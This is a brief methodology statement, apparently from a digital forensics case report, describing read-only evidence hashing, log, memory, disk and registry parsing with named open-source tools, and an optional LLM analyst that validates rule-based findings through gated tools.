Method: original evidence files were hashed with SHA-256 and accessed read-only. EVTX records were parsed with python-evtx; memory images were analysed with Volatility 3 (auto-detected OS, profile-based plugins) plus a GNU strings IOC scan; disk images (.E01/.dd) were parsed with The Sleuth Kit (mmls/fsstat/fls/icat), with E01 decompression via pyewf when needed, targeted extraction, regipy hive parsing and recursive EVTX parsing of extracted logs. Deterministic rules then generated evidence-cited findings, and an LLM analyst (when enabled) validated/extended them through gated tools. No tool can modify evidence; all derived files live in this case directory.
